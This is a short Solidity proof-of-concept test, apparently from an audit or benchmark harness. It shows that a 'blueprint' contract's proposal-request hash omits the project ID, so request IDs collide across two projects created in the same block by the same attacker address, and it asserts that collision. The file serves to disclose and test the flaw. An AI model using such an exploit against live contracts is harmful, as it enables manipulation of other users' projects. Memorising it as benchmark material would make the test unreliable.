// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 P1 = keccak256("proj-l08-a");
        bytes32 P2 = keccak256("proj-l08-b");
        string memory param = "same-param";
        string memory url = "http://x";

        // Two different projects, same block, same user, same base64RecParam.
        // proposalRequest hash omits projectId, so requestIDs collide.
        vm.prank(attacker);
        bytes32 rid1 = blueprint.createProjectIDAndProposalRequest(P1, param, url);

        vm.prank(attacker);
        bytes32 rid2 = blueprint.createProjectIDAndProposalRequest(P2, param, url);

        assertEq(rid1, rid2, "proposal requestIDs should collide across projects");

        (, bytes32 storedRid1, ) = blueprint.getProjectInfo(P1);
        (, bytes32 storedRid2, ) = blueprint.getProjectInfo(P2);
        assertEq(storedRid1, storedRid2, "stored requestProposalIDs should collide");
    }
}
